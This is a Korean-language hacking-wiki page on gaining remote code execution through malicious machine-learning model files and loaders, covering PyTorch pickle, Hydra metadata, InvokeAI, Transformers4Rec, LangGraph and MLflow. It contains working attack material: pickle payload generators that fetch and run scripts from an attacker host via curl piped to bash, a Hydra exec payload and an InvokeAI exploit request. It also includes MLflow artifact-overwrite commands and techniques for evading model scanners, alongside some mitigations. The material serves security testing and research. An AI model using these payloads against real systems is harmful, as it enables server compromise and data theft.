# <span class="translation-source-anchor" id="models-rce"></span>모델 RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>RCE로 모델 로드하기

머신러닝 모델은 보통 ONNX, TensorFlow, PyTorch 등 다양한 형식으로 공유됩니다. 이러한 모델은 개발자 컴퓨터나 프로덕션 시스템에 로드하여 사용할 수 있습니다. 일반적으로 모델에 악성 코드가 포함되어서는 안 되지만, 의도된 기능으로 또는 모델 로딩 라이브러리의 취약점으로 인해 모델을 시스템에서 임의 코드를 실행하는 데 사용할 수 있는 경우가 있습니다.

다음 표에는 이 범주에 속하는 대표적인 취약점이 나와 있습니다:

| **프레임워크 / 도구**        | **취약점(해당하는 경우 CVE)**                                                    | **RCE 벡터**                                                                                                                           | **참고 자료**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (파이썬)        | *다음에서 발생하는 안전하지 않은 역직렬화:* `torch.load` **(CVE-2025-32434)**                                                              | 모델 체크포인트에 포함된 악성 pickle로 코드 실행( `weights_only` 보호 기능 우회)                                        | |
| PyTorch **TorchServe**      | *셸토치* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF와 악성 모델 다운로드로 코드 실행 유발, 관리 API에서 Java 역직렬화 RCE 발생                                        | |
| **NVIDIA Merlin 트랜스포머4Rec** | `torch.load`를 통한 안전하지 않은 체크포인트 역직렬화 **(CVE-2025-23298)**                                           | 신뢰할 수 없는 체크포인트가 `load_model_trainer_states_from_checkpoint` 실행 중 pickle 리듀서를 트리거하여 ML 워커에서 코드 실행을 유발합니다.            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite/Redis 체크포인터) | SQLi와 안전하지 않은 MessagePack 확장 훅 **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | 사용자가 제어하는 `filter` 키가 SQL/JSON 경로 구문을 삽입하고, `UNION SELECT`가 가짜 체크포인트 행을 만들어낸 다음, `msgpack` 역직렬화가 공격자가 선택한 Python 코드를 가져와 호출합니다. | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (안전하지 않은 YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | YAML에서 모델을 로드하면 `yaml.unsafe_load`를 사용함 (코드 실행) <br> **Lambda** 레이어를 사용해 모델을 로드하면 임의의 Python 코드가 실행됨          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (TFLite 파싱)                                                                                          | 조작된 `.tflite` 모델이 정수 오버플로를 일으켜 힙이 손상됨 (잠재적 RCE)                                                      | |
| **Scikit-learn** (파이썬)   | **CVE-2020-13092** (joblib/피클)                                                                                           | `joblib.load`를 통해 모델을 로드하면 공격자가 삽입한 `__reduce__` 페이로드로 pickle이 실행됨                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (안전하지 않은 `np.load`) *논란 있음*                                                                              | `numpy.load`는 기본적으로 피클된 객체 배열을 허용함 – 악성 `.npy/.npz` 파일이 코드 실행을 유발함                                            | |
| **ONNX / ONNX 런타임**     | **CVE-2022-25882** (디렉터리 순회) <br> **CVE-2024-5187** (tar 순회)                                                    | ONNX 모델의 외부 가중치 경로가 디렉터리 밖으로 벗어날 수 있음 (임의의 파일 읽기) <br> 악성 ONNX 모델 tar 파일은 임의의 파일을 덮어쓸 수 있음 (RCE로 이어질 수 있음) | |
| ONNX Runtime (설계상 위험)  | *(CVE 없음)* ONNX 커스텀 연산자 / 제어 흐름                                                                                    | 커스텀 연산자가 있는 모델을 로드하려면 공격자가 만든 네이티브 코드를 로드해야 함. 복잡한 모델 그래프는 로직을 악용해 의도하지 않은 계산을 실행함   | |
| **NVIDIA Triton 서버**    | **CVE-2023-31036** (경로 순회)                                                                                          | `--model-control`을 활성화한 상태에서 모델 로드 API를 사용하면 상대 경로 순회를 통해 파일을 쓸 수 있음 (예: RCE를 위해 `.bashrc` 덮어쓰기)    | |
| **GGML (GGUF 형식)**      | **CVE-2024-25664 … 25668** (다중 힙 오버플로)                                                                         | 잘못된 형식의 GGUF 모델 파일은 파서에서 힙 버퍼 오버플로를 일으켜 피해자 시스템에서 임의 코드 실행을 가능하게 함                     | |
| **Keras (이전 형식)**   | *(신규 CVE 없음)* 레거시 Keras H5 모델                                                                                         | Lambda 레이어 코드가 포함된 악성 HDF5(`.h5`) 모델은 로드 시에도 코드를 실행합니다(Keras safe_mode는 이전 형식에 적용되지 않음—‘다운그레이드 공격’). | |
| **기타** (일반)        | *설계 결함* – Pickle 직렬화                                                                                         | 많은 ML 도구(예: pickle 기반 모델 형식, Python의 `pickle.load`)는 완화 조치가 없으면 모델 파일에 삽입된 임의의 코드를 실행합니다. | |
| **네모 / 유니투티에스 / 플렉스톡 (하이드라)** | 신뢰할 수 없는 메타데이터가 `hydra.utils.instantiate()`에 전달됨 **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | 공격자가 제어하는 모델 메타데이터/구성에서 `_target_`을 임의의 호출 가능 객체(예: `builtins.exec`)로 설정하면 “안전한” 형식(`.safetensors`, `.nemo`, 저장소의 `config.json`)을 사용하더라도 로드 중 실행됩니다. | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

또한 [PyTorch](https://github.com/pytorch/pytorch/security)에서 사용하는 것과 같은 Python pickle 기반 모델 중에는 `weights_only=True`로 로드하지 않으면 시스템에서 임의의 코드를 실행하는 데 악용될 수 있는 모델이 있습니다. 따라서 위 표에 나와 있지 않더라도 모든 pickle 기반 모델은 이러한 유형의 공격에 특히 취약할 수 있습니다.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>pickle 기반 체크포인트의 정적 검사 우회

제한 없이 `pickle.load()`, `joblib.load()` 또는 `torch.load(..., weights_only=False)`를 호출하는 모델 로드 경로는 단순한 파서가 아니라 코드 실행 지점입니다.<sup>[[22]](#references)</sup> PyTorch 2.6에서는 사용자 지정 pickle 모듈을 지정하지 않으면 `torch.load()`의 기본값은 `weights_only=True`입니다. 아래 예제에서 지원되지 않는 객체를 로드하려면 제한 없는 로더를 사용하거나 애플리케이션에서 이 보호 기능을 비활성화해야 합니다.<sup>[[4]](#references)</sup> 정적 검사 결과가 깨끗하더라도 이 경계는 달라지지 않습니다.<sup>[[21]](#references)</sup>

기본 `__reduce__` 원리에 대해서는 [Python pickle 역직렬화](../pentesting-web/deserialization/#pickle)를, 런타임 가져오기 검사에 대해서는 [Fickling의 ML 가져오기 허용 목록](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling)을 참조하세요.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>호출 가능 객체를 등록한 다음 `EXT2`로 조회하기

pickle은 `REDUCE`를 통해 `copyreg.add_extension`을 호출하여 공격자가 선택한 숫자 확장 코드에 모듈/이름 쌍을 등록할 수 있습니다. 이후 `EXT2`는 해당 코드를 호출 가능 객체로 조회하며, 다른 `REDUCE`가 이를 호출할 수 있습니다. 따라서 핵심 호출 가능 객체는 `GLOBAL` 또는 `STACK_GLOBAL` opcode의 피연산자가 아닙니다. Binarly는 `multiprocessing.util.spawnv_passfds`를 사용해 이를 시연했습니다. 평가한 스캐너 5개 중 4개가 이를 놓친 반면 SaferPickle은 탐지했습니다. 레지스트리 변경과 `EXT2` 조회는 동일한 언피클링 작업 내에서 발생합니다.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

이는 opcode 개요일 뿐 완전한 체크포인트가 아닙니다. 외부 로더가 주변 pickle 스트림을 허용해야 합니다. 위험한 호출 가능 객체를 찾기 위해 `GLOBAL` 피연산자만 검색하는 스캐너는 이후 조회를 놓치고, `EXT2`를 지원하지 않는 스캐너는 판정을 내리기도 전에 실패할 수 있습니다. 엄격한 허용 목록은 `copyreg.add_extension` 자체를 거부할 수도 있습니다.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>구성된 코드 객체 유형을 일반 함수 뒤에 숨기기

또 다른 피클 체인은 `type(copy.copy)`에서 `FunctionType`을, `type(copy.copy.__code__)`에서 `CodeType`을 가져온 다음, 제공된 바이트코드로 코드 객체를 구성하고 이를 함수로 감싸 호출할 수 있습니다. 공개된 변형은 `operator.methodcaller('__getattribute__', '__code__')`를 통해 `__code__`를 가져오므로, 피클에서 두 생성자 중 어느 것도 이름으로 가져올 필요가 없습니다. 이 변형의 `CodeType(...)` 필드 레이아웃과 바이트코드는 CPython 버전에 따라 다르므로, 다른 인터프리터용으로 만든 페이로드는 실행 전에 실패할 수 있습니다. SaferPickle은 시연된 샘플에 여전히 경고를 표시했지만, 이를 `suspicious`로 낮은 등급으로 분류했습니다. 평가된 다른 네 스캐너는 이를 놓쳤습니다.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>피클 인수에서 두 번째 모델 로드 트리거하기

외부 피클은 공격자가 제공한 직렬화된 모델을 인수로 받아 `torch.storage._load_from_bytes`를 호출할 수 있습니다. 이 함수는 `torch.load(io.BytesIO(b), weights_only=False)`를 호출하므로, 최상위 수준의 연산 코드 스캐너에는 단일 호출 가능 객체에 전달된 바이트로 보이더라도 중첩된 모델은 weights-only 제한 없이 역직렬화됩니다. 외부 로드에서도 해당 호출 가능 객체를 허용해야 합니다. `weights_only=True`를 사용한다고 해서 외부 피클이 이를 자동으로 허용하는 것은 아닙니다. 중첩된 바이트를 재귀적으로 검사하지 않는 스캐너는 내부의 `GLOBAL`/`REDUCE` 체인을 놓칠 수 있습니다.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>로드 시점에 레거시 피클 모듈 이름 해석하기

피클 프로토콜이 3보다 낮을 때 Python의 기본 설정인 `fix_imports=True`는 `GLOBAL` 참조의 `commands.run`을 `_compat_pickle.IMPORT_MAPPING`을 통해 `subprocess.run`으로 매핑합니다. 따라서 모듈 문자열을 문자 그대로 `subprocess` 차단 목록과 비교하는 스캐너는 런타임 호출 가능 객체를 놓칠 수 있습니다. 이 경우 호환성 매핑을 유지하고 결과로 생성된 호출 인수를 허용하는 로더가 필요합니다.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>ZIP이 아닌 체크포인트를 ZIP 전용 스캐너에서 우회시키기

연산 코드 검사와 별개로 형식 선택 단계에서도 문제가 발생할 수 있습니다. Binarly는 ModelScan 0.8.8이 `.bin`, `.pt`, `.pth`, `.ckpt` 파일을 ZIP 전용 PyTorch 스캐너로 보내고, ZIP이 아닌 피클 스트림을 일반 피클 스캐너로 넘기지 않고 건너뛴다는 사실을 발견했습니다. 또한 `torch.load()`는 받아들이지만 ModelScan과 JFrog는 검사하지 않은 레거시 TAR 모델 레이아웃도 문서화했습니다. 이는 특정 스캐너 버전의 빈틈이지, 모든 모델 스캐너에 해당하는 특성은 아닙니다.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>정적 파서가 잘못된 후반부에 도달하기 전에 실행하기

`pickletools.genops()`로 피클을 끝까지 읽는 스캐너는 유효한 `REDUCE` 뒤에 잘린 연산 코드가 있으면 예외를 일으킬 수 있습니다. 제한 없는 언피클러는 해당 후반부에 도달하기 전에 이미 호출 가능 객체를 실행했습니다. 전체 로드가 나중에 예외를 일으키더라도 마찬가지입니다. 보고된 샘플은 실행을 유발하는 `REDUCE` 바로 뒤에 잘린 `BINUNICODE`를 배치했습니다. 그 결과 `pickletools.genops()`가 실패했지만, 앞서 파일 쓰기 부작용은 이미 발생했습니다. 파싱 오류를 정상으로 처리하거나 파일을 건너뛰는 스캐너에 한해서만 우회할 수 있습니다. 성공적으로 반환된 모델이 없어도 부작용이 중요한 경우에만 유용합니다. 로드가 완료되어야 하는 대상은 이 아티팩트를 거부할 수 있습니다.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra 메타데이터 → RCE(safetensors에서도 작동)

`hydra.utils.instantiate()`는 구성/메타데이터 객체의 점으로 구분된 `_target_`을 가져와 호출합니다. Hugging Face Transformers와 같은 라이브러리가 **신뢰할 수 없는 모델 메타데이터**를 `instantiate()`에 전달하면, 공격자는 모델을 로드하는 동안 즉시 실행되는 호출 가능 객체와 인수를 제공할 수 있습니다(피클 불필요).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

페이로드 예시(`.nemo`의 `model_config.yaml`, 저장소의 `config.json` 또는 `.safetensors` 내부의 `__metadata__`에서 작동):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

핵심 사항:
- NeMo의 `restore_from/from_pretrained`, uni2TS HuggingFace 코더 및 FlexTok 로더에서 모델 초기화 전에 트리거됩니다.
- Hydra의 문자열 차단 목록은 대체 가져오기 경로(예: `enum.bltns.eval`)나 애플리케이션에서 확인하는 이름(예: `nemo.core.classes.common.os.system` → `posix`)을 통해 우회할 수 있습니다.<sup>[[14]](#references)</sup>
- FlexTok은 문자열로 변환된 메타데이터도 `ast.literal_eval`로 파싱하므로, Hydra 호출 전에 서비스 거부(CPU/메모리 폭증)가 발생할 수 있습니다.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 `torch.load`를 통한 InvokeAI RCE(CVE-2024-12029)

`InvokeAI`는 Stable Diffusion용으로 널리 사용되는 오픈 소스 웹 인터페이스입니다. **5.3.1~5.4.2** 버전에는 사용자가 임의의 URL에서 모델을 다운로드하고 로드할 수 있는 REST 엔드포인트 `/api/v2/models/install`이 노출되어 있습니다.<sup>[[1]](#references)</sup>

내부적으로 이 엔드포인트는 결국 다음을 호출합니다:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

제공된 파일이 **PyTorch 체크포인트(`*.ckpt`)** 인 경우, `torch.load`는 **피클 역직렬화**를 수행합니다.  콘텐츠가 사용자가 제어하는 URL에서 직접 제공되므로, 공격자는 체크포인트 안에 사용자 지정 `__reduce__` 메서드가 있는 악성 객체를 삽입할 수 있습니다. 이 메서드는 **역직렬화 중** 실행되어 InvokeAI 서버에서 **원격 코드 실행(RCE)** 으로 이어집니다.

이 취약점에는 **CVE-2024-12029**가 부여되었습니다(CVSS 9.8, EPSS 61.17%).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>공격 절차 안내

1. 악성 체크포인트를 만듭니다:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. 제어하는 HTTP 서버에 `payload.ckpt`를 호스팅합니다(예: `http://ATTACKER/payload.ckpt`).
3. 취약한 엔드포인트를 호출합니다(인증 불필요):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAI가 파일을 다운로드하면 `torch.load()`를 호출합니다. → `os.system` 가젯이 실행되고 공격자는 InvokeAI 프로세스의 권한으로 코드를 실행하게 됩니다.

바로 사용할 수 있는 익스플로잇: **Metasploit** 모듈 `exploit/linux/http/invokeai_rce_cve_2024_12029`이 전체 과정을 자동화합니다.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>조건

•  InvokeAI 5.3.1-5.4.2 (스캔 플래그 기본값 **false**)
•  공격자가 `/api/v2/models/install`에 접근 가능
•  프로세스에 셸 명령을 실행할 권한이 있음

#### <span class="translation-source-anchor" id="mitigations"></span>완화 방법

* **InvokeAI ≥ 5.4.3**으로 업그레이드하세요. 패치에서는 기본값을 `scan=True`로 설정하고 역직렬화 전에 악성코드 검사를 수행합니다.<sup>[[2]](#references)</sup>
* 텐서 상태 딕셔너리의 경우, 문서에 안내된 `torch.load(file, weights_only=True)` API를 사용하세요.<sup>[[26]](#references)</sup> 이렇게 하면 언피클링이 제한되지만 서비스 거부 공격까지 방지되지는 않습니다.<sup>[[4]](#references)</sup>
* 모델 소스에 대한 허용 목록/서명을 적용하고 최소 권한으로 서비스를 실행하세요.

> ⚠️ **모든** Python pickle 기반 형식(다수의 `.pt`, `.pkl`, `.ckpt`, `.pth` 파일 포함)은 신뢰할 수 없는 소스에서 가져온 경우 역직렬화하기에 본질적으로 안전하지 않다는 점을 기억하세요.

---

리버스 프록시를 사용하는 구형 InvokeAI 버전에서는 기존 모델 설치 프록시 위치에 다음 규칙을 추가하세요. Nginx는 처음 일치하는 규칙에서 처리를 멈추므로 CI 허용 목록은 `deny all`보다 앞에 와야 합니다. 순서를 바꾸면 CI 클라이언트도 차단됩니다.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 안전하지 않은 `torch.load`를 통한 NVIDIA Merlin Transformers4Rec RCE (CVE-2025-23298)

NVIDIA의 Transformers4Rec(Merlin의 일부)는 사용자가 제공한 경로에서 `torch.load()`를 직접 호출하는 안전하지 않은 체크포인트 로더를 노출했습니다. `torch.load`는 Python `pickle`에 의존하므로, 공격자가 제어하는 체크포인트는 역직렬화 중 리듀서를 통해 임의의 코드를 실행할 수 있습니다.<sup>[[5]](#references)</sup>

취약한 경로(수정 전): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

이로 인해 RCE가 발생하는 이유: Python pickle에서는 객체가 호출 가능한 객체와 인수를 반환하는 리듀서(`__reduce__`/`__setstate__`)를 정의할 수 있습니다. 언피클링 중에 이 호출 가능한 객체가 실행됩니다. 이러한 객체가 체크포인트에 포함되어 있으면 가중치를 사용하기도 전에 실행됩니다.

최소 악성 체크포인트 예시:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

전달 경로와 피해 범위:
- 저장소, 버킷 또는 아티팩트 레지스트리를 통해 공유되는 트로이 목마화된 체크포인트/모델
- 체크포인트를 자동으로 로드하는 자동 재개/배포 파이프라인
- 실행은 학습/추론 워커 내부에서 이루어지며, 컨테이너에서 root를 사용하는 경우처럼 높은 권한으로 실행되는 경우가 많습니다.

수정 사항: 커밋 [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)(PR #802)에서는 직접 호출하던 `torch.load()`를 `transformers4rec/utils/serialization.py`에 구현된 제한적 허용 목록 기반 역직렬화기로 대체했습니다. 새 로더는 유형/필드를 검증하고 로드 중 임의의 호출 가능한 객체가 실행되지 않도록 방지합니다.<sup>[[7]](#references)</sup>

PyTorch 체크포인트에 관한 보안 지침:
- 신뢰할 수 없는 데이터를 언피클링하지 마세요. 가능하면 [Safetensors](https://huggingface.co/docs/safetensors/index) 또는 ONNX와 같이 실행 코드를 포함하지 않는 형식을 사용하세요.
- PyTorch 직렬화를 반드시 사용해야 하는 경우 `weights_only=True`(최신 PyTorch에서 지원)를 설정하거나 Transformers4Rec 패치와 유사한 사용자 지정 허용 목록 기반 언피클러를 사용하세요.<sup>[[4]](#references)</sup>
- 모델의 출처/서명을 확인하고 역직렬화를 샌드박싱하세요(seccomp/AppArmor, 비루트 사용자, 제한된 파일 시스템, 외부 네트워크 연결 차단).
- 체크포인트 로드 시점에 ML 서비스에서 예상치 못한 자식 프로세스가 생성되는지 모니터링하고 `torch.load()`/`pickle` 사용을 추적하세요.

POC 및 취약점/패치 참고 자료:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- 패치 전 취약한 로더: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- 악성 체크포인트 POC: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- 패치 후 로더: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>예시 – 악성 PyTorch 모델 만들기

- 모델 만들기:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- 모델 불러오기:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Tencent FaceDetection-DSFD resnet 역직렬화 (CVE-2025-13715 / ZDI-25-1183)

Tencent의 FaceDetection-DSFD는 사용자 제어 데이터를 역직렬화하는 `resnet` 엔드포인트를 노출합니다. ZDI는 원격 공격자가 피해자가 악성 페이지/파일을 로드하도록 유도하고, 조작된 직렬화 블롭을 해당 엔드포인트로 보내게 한 뒤, `root` 권한으로 역직렬화를 실행해 시스템을 완전히 장악할 수 있음을 확인했습니다.

공격 흐름은 일반적인 pickle 악용 방식과 비슷합니다:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

역직렬화 중에 접근 가능한 모든 가젯(생성자, `__setstate__`, 프레임워크 콜백 등)은 전송 수단이 HTTP, WebSocket, 감시 중인 디렉터리에 저장된 파일 중 무엇이든 같은 방식으로 무기화될 수 있습니다.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph 체크포인터 SQLi → MessagePack RCE

이 공격 체인이 흥미로운 이유는 공격자가 **악성 모델 파일을 업로드할 필요가 없기 때문입니다**. 대신 애플리케이션은 **AI 에이전트 영속성 API** (`get_state_history(..., filter=...)`)를 노출하며, 사용자 입력은 체크포인터 쿼리 빌더에 전달됩니다.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. 메타데이터 필터의 구조적 SQLi

취약한 SQLite 패턴은 다음과 같습니다:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

값은 나중에 바인딩되지만, `query_key`가 **JSON 경로 문자열**에 연결되므로, 딕셔너리 키 안의 `'`가 `'$.{query_key}'`를 벗어나 SQL을 삽입합니다. 같은 교훈은 **JSON 경로, 식별자, 연산자, `LIMIT`, TTL 필드**에도 적용됩니다. 플레이스홀더는 값만 보호할 뿐, 쿼리의 구조적 구문은 보호하지 않습니다.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT`는 데이터 탈취뿐 아니라 후속 처리 지점도 노릴 수 있음

쿼리는 `type`과 직렬화된 `checkpoint` 바이트를 반환하며, 이후 다음과 같이 사용됩니다:

```python
self.serde.loads_typed((type, checkpoint))
```

즉, `WHERE` 절의 SQLi로 **가짜 결과 행**을 삽입할 수 있습니다:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

이후 코드가 선택된 열을 파싱하거나 역직렬화하거나 쓰거나 실행한다면, 해당 열을 그 처리 지점에 연결하세요. 이 사례에서 가짜 행은 SQLi를 **공격자 제어 역직렬화**로 이어지게 합니다.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. 안전하지 않은 MessagePack 확장 후크는 코드 가젯과 같은 역할을 함

LangGraph의 `msgpack` 경로는 중첩된 튜플을 언팩하고 다음을 실행하는 사용자 지정 확장 후크를 사용했습니다:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

따라서 `("os", "system", "id > /tmp/pwned")`와 동등한 내용을 인코딩한 MessagePack 확장 객체는 `os`를 가져오고 `system`을 찾아 명령을 실행합니다. AI 프레임워크를 검토할 때 동적 임포트, 리플렉션 또는 임의의 호출 가능 객체 디스패치를 수행하는 **사용자 지정 MessagePack/JSON/pickle 리바이버**를 살펴보세요.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. 에이전트 프레임워크를 위한 실용적인 감사 패턴

다음에 도달하는 사용자 제어 입력을 검토하세요:
- 상태 이력 / 메모리 / 재생 / 체크포인트 목록 API
- SQL 또는 Redis 쿼리 조각을 생성하는 구조화된 필터 빌더
- 사용자 지정 역직렬 변환기(`pickle`, `msgpack`, `json` 객체 훅, YAML 생성자)
- 영속성 계층에서 반환된 행을 신뢰하는 복구 경로

이 구체적인 공격 경로는 신뢰할 수 없는 사용자가 `filter`를 제어할 수 있는 경우 **SQLite** 또는 **Redis** 체크포인터를 사용하는 셀프 호스팅 LangGraph 배포에 영향을 미쳤습니다. 공개 자료에 명시된 패치 버전은 `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+`, `langgraph-checkpoint 4.0.1+`입니다.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFunc 아티팩트를 덮어써서 발생하는 pickle RCE

`PythonModel`에서 생성된 MLflow PyFunc는 직렬화된 객체를 `python_model.pkl`로 저장할 수 있습니다. 모델 메타데이터는 로더로 `mlflow.pyfunc.model`을 지정하며, MLflow 구현은 저장된 Python 모델에 이 파일명을 사용합니다. 따라서 아티팩트 저장소에 대한 쓰기 권한이 있으면, 나중에 모델을 불러오는 다른 애플리케이션에서 코드 실행으로 이어질 수 있습니다.<sup>[[17]](#references)[[18]](#references)</sup>

유효한 공격 경로는 **아티팩트 쓰기 권한 → pickle 교체 → 추론 소비자가 다시 로드하도록 유도**하는 것입니다. 프록시를 사용하는 `mlflow-artifacts:/...` 루트를 설정한 실험에서는 실험, 실행 및 모델 아티팩트 경로를 열거합니다. 추적 서버는 `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`에 `GET` 및 `PUT`을 제공합니다.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

최소한의 리듀서는 소비자가 아티팩트의 피클을 해제하는 즉시 명령을 실행할 수 있습니다. `MLmodel`에 선언된 Python 버전으로 페이로드를 생성하면 호환성 문제를 방지할 수 있습니다.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

예측, 채점 또는 배포처럼 **기존 모델을 로드하는** 작업을 트리거합니다. 학습을 먼저 수행하면 악성 아티팩트가 새 모델로 대체될 수 있으므로 먼저 재학습하지 마세요. 애플리케이션 오류가 발생해도 악용이 입증되지 않는 것은 아닙니다. 리듀서는 사용 가능한 모델 대신 명령의 정수 종료 상태를 반환합니다. 먼저 ICMP 또는 HTTP 콜백처럼 관찰 가능한 부작용을 확인한 다음 최종 페이로드로 교체합니다.<sup>[[20]](#references)</sup>

